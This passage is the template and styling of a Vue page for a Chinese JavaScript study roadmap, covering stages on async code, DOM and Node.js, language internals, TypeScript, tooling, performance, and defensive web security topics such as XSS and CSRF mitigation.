      <h4>5.3 Date → Temporal — 旧 Date 痛点 + ES2026 Temporal 新方案</h4>
      <CodeBlock :code="codeS5_3" />
    </div>
    <div class="stage1-item" id="s5-4">
      <h4>5.4 Array — 完整原型方法分类（可变 vs 不可变）</h4>
      <CodeBlock :code="codeS5_4" />
    </div>
    <div class="stage1-item" id="s5-5">
      <h4>5.5 Object — 属性描述符 + 对象控制 + 类型检测全方案</h4>
      <CodeBlock :code="codeS5_5" />
    </div>
    <div class="stage1-item" id="s5-6">
      <h4>5.6 RegExp — 正则表达式，处理字符串的瑞士军刀</h4>
      <CodeBlock :code="codeS5_6" />
    </div>
    <div class="stage1-item" id="s5-7">
      <h4>5.7 Set / Map / WeakSet / WeakMap — ES2015 新增集合类型，解决Object字典局限性</h4>
      <CodeBlock :code="codeS5_7" />
    </div>
    <div class="stage1-item" id="s5-practice">
      <h4>🛠 配套实操 — 深拷贝 + 防抖节流 + 常用正则校验（邮箱/手机/URL/ID/密码）</h4>
      <CodeBlock :code="codeS5_practice" />
    </div>
  </div>

  <!-- ==================== 阶段 6：异步体系 ==================== -->
  <div class="card stage-section" id="stage-6">
    <div class="stage-header"><span class="stage-badge s-core">阶段6</span><h3>JS 异步体系完整闭环（5天）★ 重点</h3></div>
    <div class="stage1-item" id="s6-1">
      <h4>6.1 异步产生的根源：JS 单线程机制 — 同步阻塞 + 事件循环</h4>
      <CodeBlock :code="codeS6_1" />
    </div>
    <div class="stage1-item" id="s6-2">
      <h4>6.2 异步发展史 1：回调函数 Callback — 回调地狱与根本问题</h4>
      <CodeBlock :code="codeS6_2" />
    </div>
    <div class="stage1-item" id="s6-3">
      <h4>6.3 异步发展史 2：Promise — 三种状态不可逆 + 链式调用 + 异常穿透</h4>
      <CodeBlock :code="codeS6_3" />
    </div>
    <div class="stage1-item" id="s6-4">
      <h4>6.4 异步发展史 3：Generator 生成器 + co 库 — 同步写法异步执行</h4>
      <CodeBlock :code="codeS6_4" />
    </div>
    <div class="stage1-item" id="s6-5">
      <h4>6.5 异步终极方案：async/await — try/catch + 串行并行 + 顶层await + for await of</h4>
      <CodeBlock :code="codeS6_5" />
    </div>
    <div class="stage1-item" id="s6-6">
      <h4>6.6 浏览器异步 API — setTimeout/setInterval / rAF / fetch / WebSocket</h4>
      <CodeBlock :code="codeS6_6" />
    </div>
    <div class="stage1-item" id="s6-7">
      <h4>6.7 Node.js 异步 API — fs 异步读写 / Stream 流处理 / EventEmitter</h4>
      <CodeBlock :code="codeS6_7" />
    </div>
    <div class="stage1-item" id="s6-8">
      <h4>6.8 异步并发控制 — 批量请求限流 & 并发池实现</h4>
      <CodeBlock :code="codeS6_8" />
    </div>
    <div class="stage1-item" id="s6-practice">
      <h4>🛠 配套实操 — 封装通用请求 + 手写Promise + 批量并发限制工具</h4>
      <CodeBlock :code="codeS6_practice" />
    </div>
  </div>

  <!-- ==================== 阶段 7：双环境 ==================== -->
  <div class="card stage-section" id="stage-7">
    <div class="stage-header"><span class="stage-badge s-warm">阶段7</span><h3>双环境：浏览器 BOM/DOM + Node.js（7天）</h3></div>
    <div class="stage1-item" id="s7-1">
      <h4>7.1 DOM 完全指南 ★ — 选择器 / DOM操作 / 属性样式 / 事件机制 / 表单处理</h4>
      <CodeBlock :code="codeS7_1" />
    </div>
    <div class="stage1-item" id="s7-2">
      <h4>7.2 BOM 核心 API — window / location / history / navigator / 存储(Storage/Cookie)</h4>
      <CodeBlock :code="codeS7_2" />
    </div>
    <div class="stage1-item" id="s7-3">
      <h4>7.3 Node.js 核心 — 全局变量 / 内置模块(fs/path/os/http) / CommonJS / 手写http服务器</h4>
      <CodeBlock :code="codeS7_3" />
    </div>
    <div class="stage1-item" id="s7-practice">
      <h4>🛠 配套实操 — 原生JS TodoList（MVC） + Node.js 手写静态文件服务器</h4>
      <CodeBlock :code="codeS7_practice" />
    </div>
  </div>

  <!-- ==================== 阶段 8：底层原理 ==================== -->
  <div class="card stage-section" id="stage-8">
    <div class="stage-header"><span class="stage-badge s-core">阶段8</span><h3>JS 底层核心原理（8~10天）★ 拔高</h3></div>
    <div class="stage1-item" id="s8-1">
      <h4>8.1 执行上下文 EC — 全局/函数/eval 三种 + 创建/执行两阶段 + 变量提升本质</h4>
      <CodeBlock :code="codeS8_1" />
    </div>
    <div class="stage1-item" id="s8-2">
      <h4>8.2 作用域链 — 三种作用域 + 词法作用域 + 由内向外查找规则</h4>
      <CodeBlock :code="codeS8_2" />
    </div>
    <div class="stage1-item" id="s8-3">
      <h4>8.3 闭包 Closure ★ — 内部函数"记住"外部变量 + 四大实战应用 + 循环陷阱</h4>
      <CodeBlock :code="codeS8_3" />
    </div>
    <div class="stage1-item" id="s8-4">
      <h4>8.4 this 五大场景 ★ — 普通/方法/new/call-apply-bind/箭头 + 优先级排序</h4>
      <CodeBlock :code="codeS8_4" />
    </div>
    <div class="stage1-item" id="s8-5">
      <h4>8.5 原型链 ★ — prototype/__proto__/constructor 三角关系 + 5种继承 + class底层</h4>
      <CodeBlock :code="codeS8_5" />
    </div>
    <div class="stage1-item" id="s8-6">
      <h4>8.6 内存 & GC — 栈/堆分配 + V8 新生代/老生代 GC + 内存泄漏 + WeakMap</h4>
      <CodeBlock :code="codeS8_6" />
    </div>
    <div class="stage1-item" id="s8-7">
      <h4>8.7 Event Loop ★ — 宏任务/微任务 + 浏览器/Node 区别 + 经典面试题逐行分析</h4>
      <CodeBlock :code="codeS8_7" />
    </div>
    <div class="stage1-item" id="s8-practice">
      <h4>🛠 配套实操 — 手写call/apply/bind + 寄生组合继承 + 防抖节流 + 发布订阅EventEmitter</h4>
      <CodeBlock :code="codeS8_practice" />
    </div>
  </div>

  <!-- ==================== 阶段 9：TS 衔接 ==================== -->
  <div class="card stage-section" id="stage-9">
    <div class="stage-header"><span class="stage-badge s-warm">阶段9</span><h3>JS 弱类型痛点补齐 → TypeScript 7 无缝衔接（5天）</h3></div>
    <div class="stage1-item" id="s9-1">
      <h4>9.1 TS 基础类型体系 — 原类型 / 联合类型 / 交叉类型 / 字面量类型 / unknown vs any</h4>
      <CodeBlock :code="codeS9_1" lang="typescript" />
    </div>
    <div class="stage1-item" id="s9-2">
      <h4>9.2 interface / type — 对象/数组/函数的完整类型约束 + 函数重载</h4>
      <CodeBlock :code="codeS9_2" lang="typescript" />
    </div>
    <div class="stage1-item" id="s9-3">
      <h4>9.3 泛型 Generics ★ — 基础泛型 → 泛型约束 → 12 个内置工具类型（Partial/Required/Pick/Omit/Record…）</h4>
      <CodeBlock :code="codeS9_3" lang="typescript" />
    </div>
    <div class="stage1-item" id="s9-4">
      <h4>9.4 TS 类体系 — 修饰符 / abstract 抽象类 / implements 接口实现 / 装饰器</h4>
      <CodeBlock :code="codeS9_4" lang="typescript" />
    </div>
    <div class="stage1-item" id="s9-5">
      <h4>9.5 TS 7.0 最新特性 + 严格模式 tsconfig 配置 + Vite+TS 标准工程结构</h4>
      <CodeBlock :code="codeS9_5" lang="typescript" />
    </div>
    <div class="stage1-item" id="s9-6">
      <h4>9.6 JS → TS 迁移实战 ★ — 5 步迁移法 + axios 泛型封装 + TypedStorage/CachedStorage 工具类</h4>
      <CodeBlock :code="codeS9_6" lang="typescript" />
    </div>
    <div class="stage1-item" id="s9-practice">
      <h4>🛠 配套实操 — axios 类型封装（拦截器/token刷新） + Storage 类型封装（localStorage/sessionStorage/TTL过期）</h4>
      <CodeBlock :code="codeS9_practice" lang="typescript" />
    </div>
  </div>

  <!-- ==================== 阶段 10：手写 API ==================== -->
  <div class="card stage-section" id="stage-10">
    <div class="stage-header"><span class="stage-badge s-proj">阶段10</span><h3>手写原生 API & 设计模式 & 响应式原理（5天）</h3></div>
    <div class="stage1-item" id="s10-1">
      <h4>10.1 手写原生 JS 方法 ★ — forEach/map/filter/reduce + Promise/new/instanceof + 深拷贝/防抖节流</h4>
      <CodeBlock :code="codeS10_1" />
    </div>
    <div class="stage1-item" id="s10-2">
      <h4>10.2 六种设计模式 — 单例 / 发布订阅 / 观察者 / 工厂 / 装饰器 / 代理（含 Proxy 拦截演示）</h4>
      <CodeBlock :code="codeS10_2" />
    </div>
    <div class="stage1-item" id="s10-3">
      <h4>10.3 手写数据响应式原理 ★ — defineProperty(Vue2) → Proxy(Vue3) → ref → computed（Vue 响应式前置基础）</h4>
      <CodeBlock :code="codeS10_3" />
    </div>
  </div>

  <!-- ==================== 阶段 11：工程化体系 ==================== -->
  <div class="card stage-section" id="stage-11">
    <div class="stage-header"><span class="stage-badge s-warm">阶段11</span><h3>JS 工程化体系（4天）</h3></div>
    <div class="knowledge-grid">
      <div class="know-item"><strong>模块化发展史</strong><br/>IIFE → CommonJS → AMD → UMD → ES Module</div>
      <div class="know-item"><strong>Git 版本管理</strong><br/>规范提交（Conventional Commits）、分支策略</div>
      <div class="know-item"><strong>Vite 构建</strong><br/>ESBuild预构建、HMR热更新、环境变量、打包优化</div>
      <div class="know-item"><strong>ESLint + Prettier</strong><br/>代码规范强制校验、保存自动格式化</div>
      <div class="know-item"><strong>单元测试</strong><br/>Vitest 编写工具函数测试用例、覆盖率</div>
      <div class="know-item"><strong>兼容处理</strong><br/>polyfill、core-js 垫片、browserslist 配置</div>
    </div>
    <div class="stage1-item" id="s11-1">
      <h4>11.1 模块化发展史 — IIFE → CommonJS → AMD → UMD → ES Module</h4>
      <CodeBlock :code="codeS11_1" />
    </div>
    <div class="stage1-item" id="s11-2">
      <h4>11.2 Git 版本管理规范 — Conventional Commits + 分支管理策略</h4>
      <CodeBlock :code="codeS11_2" />
    </div>
    <div class="stage1-item" id="s11-3">
      <h4>11.3 Vite 构建工具 — 原理、配置、环境变量、打包</h4>
      <CodeBlock :code="codeS11_3" />
    </div>
    <div class="stage1-item" id="s11-4">
      <h4>11.4 ESLint + Prettier — 代码规范自动校验 + 格式化</h4>
      <CodeBlock :code="codeS11_4" />
    </div>
    <div class="stage1-item" id="s11-5">
      <h4>11.5 单元测试 — Vitest 编写 JS 工具函数测试</h4>
      <CodeBlock :code="codeS11_5" />
    </div>
    <div class="stage1-item" id="s11-6">
      <h4>11.6 浏览器兼容处理 — polyfill / core-js / browserslist</h4>
      <CodeBlock :code="codeS11_6" />
    </div>
  </div>

  <!-- ==================== 阶段 12：性能优化 & 安全体系 ==================== -->

  <div class="card stage-section" id="stage-12">
    <div class="stage-header"><span class="stage-badge s-warm">阶段12</span><h3>性能优化 & 内存排查 & 安全体系（4天）</h3></div>
    <div class="knowledge-grid">
      <div class="know-item"><strong>代码优化</strong><br/>循环优化、DOM缓存、虚拟列表、图片懒加载、defer/async</div>
      <div class="know-item"><strong>内存排查</strong><br/>Chrome DevTools Memory面板、堆快照分析、内存泄漏定位</div>
      <div class="know-item"><strong>网络优化</strong><br/>请求合并、防抖、HTTP缓存（强缓存/协商缓存）</div>
      <div class="know-item"><strong>XSS 攻击</strong><br/>跨站脚本。输入转义、CSP策略、HttpOnly Cookie</div>
      <div class="know-item"><strong>CSRF 攻击</strong><br/>跨站请求伪造。Token校验、SameSite Cookie</div>
      <div class="know-item"><strong>注入 & eval</strong><br/>代码注入风险。禁止eval()、严格输入校验</div>
    </div>
    <div class="stage1-item" id="s12-1">
      <h4>12.1 代码层面优化 — 循环优化 / DOM 缓存 / 虚拟列表 / 图片懒加载 / 脚本加载</h4>
      <CodeBlock :code="codeS12_1" />
    </div>
    <div class="stage1-item" id="s12-2">
      <h4>12.2 内存优化 — Chrome DevTools Memory 面板 / 堆快照分析 / 常见泄漏场景</h4>
      <CodeBlock :code="codeS12_2" />
    </div>
    <div class="stage1-item" id="s12-3">
      <h4>12.3 网络优化 — 请求合并 / 防抖节流 / HTTP 缓存（强缓存 + 协商缓存）</h4>
      <CodeBlock :code="codeS12_3" />
    </div>
    <div class="stage1-item" id="s12-4">
      <h4>12.4 JS 安全问题 — XSS / CSRF / 注入攻击 / 代码执行 / eval 隐患</h4>
      <CodeBlock :code="codeS12_4" />
    </div>
  </div>

  <!-- ==================== 阶段 13：全栈实战 ==================== -->
  <div class="card stage-section" id="stage-13">
    <div class="stage-header"><span class="stage-badge s-proj">阶段13</span><h3>全栈综合实战项目（7~10天）终极验收</h3></div>
    <div class="knowledge-grid">
      <div class="know-item"><strong>客户端项目</strong><br/>TS7 + Vite 企业管理系统。统一请求封装、Storage类型化、路由、表格/分页/弹窗组件、登录鉴权</div>
      <div class="know-item"><strong>服务端项目</strong><br/>Node + 原生 http 静态服务+API接口。路由分发、JSON文件CRUD、跨域处理、登录中间件</div>
    </div>
    <div class="stage1-item" id="s13-1">
      <h4>13.1 项目总览 & 架构 & 运行指南 & 打包部署</h4>
      <CodeBlock :code="codeS13_1" />
    </div>

    <!-- 项目入口卡片 -->
    <div style="display: flex; gap: 16px; flex-wrap: wrap; margin-top: 16px;">
      <router-link to="/project/enterprise-admin" class="project-card-link" id="project-enterprise-admin">
        <div class="project-entry-card">
          <div class="project-card-icon">🖥️</div>
          <div class="project-card-body">
            <h4>客户端项目：企业管理系统基座</h4>
            <p>TS7 + Vite · 手写哈希路由 · 表格/分页/弹窗组件<br/>axios 封装 · Token 管理 · 全局状态</p>
            <span class="project-card-badge">📁 查看完整代码 →</span>
          </div>
        </div>
      </router-link>
      <router-link to="/project/node-api-server" class="project-card-link" id="project-node-api-server">
        <div class="project-entry-card">
          <div class="project-card-icon">⚙️</div>
          <div class="project-card-body">
            <h4>服务端项目：Node API 接口服务</h4>
            <p>原生 http 模块 · 手写路由分发 · JSON 文件 CRUD<br/>CORS 跨域 · JWT 鉴权中间件 · 统一响应格式</p>
            <span class="project-card-badge">📁 查看完整代码 →</span>
          </div>
        </div>
      </router-link>
    </div>
  </div>

  <!-- ==================== 产出总结 ==================== -->
  <div class="card stage-section" id="summary">
    <div class="stage-header"><h3>🏆 学完 13 阶段的收获</h3></div>
    <div class="knowledge-grid">
      <div class="know-item">✅ JS 基础语法滚瓜烂熟</div>
      <div class="know-item">✅ ES2015~ES2026 新特性全覆盖</div>
      <div class="know-item">✅ 异步编程（Promise/async）精通</div>
      <div class="know-item">✅ this/闭包/原型/EventLoop 面试横扫</div>
      <div class="know-item">✅ 手写 10+ 原生 API</div>
      <div class="know-item">✅ 浏览器 DOM + Node.js 双环境开发</div>
      <div class="know-item">✅ TypeScript 7.0 从零到实战</div>
      <div class="know-item">✅ 工程化 + 性能 + 安全体系</div>
    </div>
  </div>
    </main>
  </div>
</template>

<style scoped>
/* ==================== 整体布局 ==================== */
.js-demos-layout {
  display: flex;
  gap: 0;
  align-items: flex-start;
}

/* ==================== 左侧目录侧边栏 ==================== */
.toc-sidebar {
  position: sticky;
  top: 80px;
  width: 220px;
  min-width: 220px;
  max-height: calc(100vh - 100px);
  overflow-y: auto;
  background: var(--color-bg-dim, rgba(127,127,127,0.04));
  border-radius: 0 10px 10px 0;
  padding: 14px 12px;
  font-size: 12px;
  line-height: 1.6;
  border: 1px solid var(--color-border, rgba(127,127,127,0.12));
  border-left: none;
  flex-shrink: 0;
  margin: 0;
}

/* 目录切换按钮 */
.toc-toggle-btn {
  position: sticky;
  top: 80px;
  width: 22px;
  min-width: 22px;
  height: 48px;
  padding: 0;
  border: 1px solid var(--color-border, rgba(127,127,127,0.12));
  border-left: none;
  background: var(--color-bg-dim, rgba(127,127,127,0.06));
  color: var(--color-text-dim, #888);
  cursor: pointer;
  font-size: 11px;
  display: flex;
  align-items: center;
  justify-content: center;
  border-radius: 0 6px 6px 0;
  transition: background 0.2s, color 0.2s;
  flex-shrink: 0;
  z-index: 10;
}
.toc-toggle-btn:hover {
  background: var(--color-accent, rgba(66,184,131,0.15));
  color: var(--color-accent, #42b883);
}

/* 侧边栏隐藏时：按钮靠最左侧 */
.js-demos-layout.toc-hidden .toc-toggle-btn {
  border-left: 1px solid var(--color-border, rgba(127,127,127,0.12));
  border-radius: 0 6px 6px 0;
  margin-right: 4px;
}
.toc-title {
  font-weight: 700;
  font-size: 13px;
  color: var(--color-accent, #42b883);
  margin-bottom: 10px;
  padding-bottom: 8px;
  border-bottom: 1px solid var(--color-border, rgba(127,127,127,0.15));
}

/* 目录条目 */
.toc-nav {
  display: flex;
  flex-direction: column;
  gap: 2px;
}
.toc-item {
  display: flex;
  align-items: baseline;
  cursor: pointer;
  padding: 3px 6px;
  border-radius: 5px;
  transition: background 0.15s, color 0.15s;
  color: var(--color-text-dim, #999);
}
.toc-item:hover {
  background: rgba(127,127,127,0.1);
  color: var(--color-text, #e0e0e0);
}
.toc-item.active {
  background: rgba(66,184,131,0.12);
  color: var(--color-accent, #42b883);
  font-weight: 600;
}
.toc-item.active .toc-toggle {
  color: var(--color-accent, #42b883);
}

/* 目录级别缩进 */
.toc-l1 { padding-left: 2px; }
.toc-l2 { padding-left: 18px; }
.toc-l3 { padding-left: 34px; font-size: 11px; }

/* 展开/收折箭头 */
.toc-toggle {
  width: 16px;
  min-width: 16px;
  font-size: 10px;
  color: var(--color-text-dim, #777);
  transition: transform 0.2s;
}
.toc-toggle.toc-dot {
  font-size: 6px;
}
.toc-label {
  flex: 1;
  min-width: 0;
  overflow: hidden;
  text-overflow: ellipsis;
  white-space: nowrap;
}

/* 主内容区 */
.js-demos-content {
  flex: 1;
  min-width: 0;
}

/* 移动端隐藏侧边栏 */
@media (max-width: 900px) {
  .js-demos-layout {
    flex-direction: column;
  }
  .toc-sidebar {
    position: static;
    width: 100%;
    min-width: unset;
    max-height: none;
    order: -1;
    border-radius: 0;
    border-left: 1px solid var(--color-border, rgba(127,127,127,0.12));
  }
  .toc-toggle-btn {
    display: none;
  }
}

/* ==================== 阶段概览网格 ==================== */
.stage-overview {
  display: grid;
  grid-template-columns: repeat(auto-fill, minmax(300px, 1fr));
  gap: 10px;
  margin-top: 14px;
}

/* ==================== 阶段卡片 ==================== */
.stage-card {
  display: flex;
  flex-direction: column;
  border-radius: 8px;
  padding: 10px 12px;
  border-left: 3px solid transparent;
  font-size: 12px;
  line-height: 1.5;
}
.stage-card.s-warm  { background: rgba(230,162,60,0.06);  border-left-color: #e6a23c; }
.stage-card.s-core  { background: rgba(66,184,131,0.07);  border-left-color: #42b883; }
.stage-card.s-proj  { background: rgba(64,158,255,0.07);  border-left-color: #409eff; }
.stage-card-last { grid-column: 1 / -1; }

/* 卡片头部: 编号 + 标题 + 天数 */
.sc-head {
  display: flex;
  align-items: baseline;
  gap: 8px;
  margin-bottom: 8px;
}
.sc-num {
  display: inline-flex;
  align-items: center;
  justify-content: center;
  min-width: 28px;
  height: 20px;
  padding: 0 6px;
  border-radius: 10px;
  font-size: 11px;
  font-weight: 700;
  color: #fff;
  flex-shrink: 0;
}
.s-warm .sc-num { background: #e6a23c; }
.s-core .sc-num { background: #42b883; }
.s-proj .sc-num { background: #409eff; }

.sc-title {
  font-weight: 700;
  font-size: 13px;
  color: var(--color-text, #e0e0e0);
}
.sc-days {
  margin-left: auto;
  font-size: 11px;
  color: var(--color-text-dim, #999);
  white-space: nowrap;
  flex-shrink: 0;
}

/* 知识点标签（代码风格） */
.sc-tags {
  display: flex;
  flex-wrap: wrap;
  gap: 4px;
  align-items: flex-start;
}
.sc-tags code {
  display: inline-block;
  padding: 1px 7px;
  font-size: 11px;
  font-family: 'Cascadia Code', 'Fira Code', Consolas, monospace;
  background: rgba(127,127,127,0.12);
  border-radius: 4px;
  color: var(--color-text-dim, #aaa);
  white-space: nowrap;
  line-height: 1.7;
}

/* 阶段标题徽章（下方详情区复用） */
.stage-badge {
  display: inline-block;
  padding: 2px 10px;
  border-radius: 12px;
  font-size: 12px;
  font-weight: 600;
  white-space: nowrap;
}
.s-core { background: rgba(66,184,131,0.18); color: #42b883; }
.s-warm { background: rgba(230,162,60,0.12); color: #e6a23c; }
.s-proj { background: rgba(64,158,255,0.14); color: #409eff; }

/* ==================== 阶段1&2 代码块容器 ==================== */
.stage1-item {
  margin-bottom: 16px;
}
.stage1-item h4 {
  font-size: 14px;
  color: var(--color-accent, #42b883);
  margin-bottom: 6px;
}
/* ==================== 阶段区块 ==================== */
.stage-section {
  margin-top: 0 !important;
}
.stage-header {
  display: flex;
  align-items: center;
  gap: 12px;
  margin-bottom: 16px;
  padding-bottom: 12px;
  border-bottom: 1px solid var(--color-border, rgba(127,127,127,0.15));
}
.stage-header h3 {
  margin: 0;
  font-size: 18px;
}

/* ==================== 知识卡片网格 ==================== */
.knowledge-grid {
  display: grid;
  grid-template-columns: repeat(auto-fill, minmax(280px, 1fr));
  gap: 12px;
  margin-top: 12px;
}
.know-item {
  padding: 12px 14px;
  background: var(--color-bg-dim, rgba(127,127,127,0.05));
  border-radius: 8px;
  font-size: 13px;
  color: var(--color-text-dim);
  line-height: 1.7;
}
.know-item strong {
  color: var(--color-accent, #42b883);
}

/* ==================== Demo 区域（复用） ==================== */
.demo-area {
  margin-bottom: 20px;
  padding: 14px;
  background: var(--color-bg-dim, rgba(127,127,127,0.04));
  border-radius: 10px;
  border: 1px solid var(--color-border, rgba(127,127,127,0.12));
}
.demo-area h4 {
  color: var(--color-warning, #e6a23c);
  margin-bottom: 6px;
  font-size: 16px;
}
.demo-explain {
  font-size: 13px;
  color: var(--color-text-dim);
  margin-bottom: 10px;
  line-height: 1.6;
}
.demo-highlight {
  border-color: var(--color-accent, #42b883);
  background: rgba(66,184,131,0.06);
}
.result-box {
  margin-top: 10px;
  padding: 14px;
  background: #1e1e2e;
  color: #cdd6f4;
  border-radius: 8px;
  font-family: 'Cascadia Code', 'Fira Code', Consolas, monospace;
  font-size: 13px;
  line-height: 1.7;
  white-space: pre-wrap;
  word-break: break-all;
  overflow-x: auto;
}
.btn-accent {
  background: var(--color-accent, #42b883);
  color: #fff;
  border: none;
  padding: 8px 18px;
  border-radius: 6px;
  cursor: pointer;
  font-size: 14px;
  transition: opacity 0.2s;
}
.btn-accent:hover { opacity: 0.85; }

/* ==================== 阶段13 项目入口卡片 ==================== */
.project-card-link {
  flex: 1;
  min-width: 280px;
  text-decoration: none;
  color: inherit;
  border-radius: 12px;
  transition: transform 0.2s, box-shadow 0.2s;
}
.project-card-link:hover {
  transform: translateY(-2px);
  box-shadow: 0 6px 24px rgba(66, 184, 131, 0.15);
}
.project-entry-card {
  display: flex;
  align-items: flex-start;
  gap: 14px;
  padding: 20px 22px;
  background: var(--color-bg-card, rgba(127, 127, 127, 0.05));
  border: 1px solid var(--color-border, rgba(127, 127, 127, 0.15));
  border-radius: 12px;
  height: 100%;
  transition: border-color 0.2s, background 0.2s;
}
.project-card-link:hover .project-entry-card {
  border-color: rgba(66, 184, 131, 0.4);
  background: rgba(66, 184, 131, 0.06);
}
.project-card-icon {
  font-size: 28px;
  flex-shrink: 0;
  line-height: 1;
  margin-top: 2px;
}
.project-card-body h4 {
  font-size: 15px;
  font-weight: 700;
  margin: 0 0 6px;
  color: var(--color-text, #e0e0e0);
}
.project-card-body p {
  font-size: 12px;
  line-height: 1.6;
  color: var(--color-text-dim, #999);
  margin: 0 0 8px;
}
.project-card-badge {
  display: inline-block;
  font-size: 12px;
  color: var(--color-accent, #42b883);
  font-weight: 600;
}
</style>
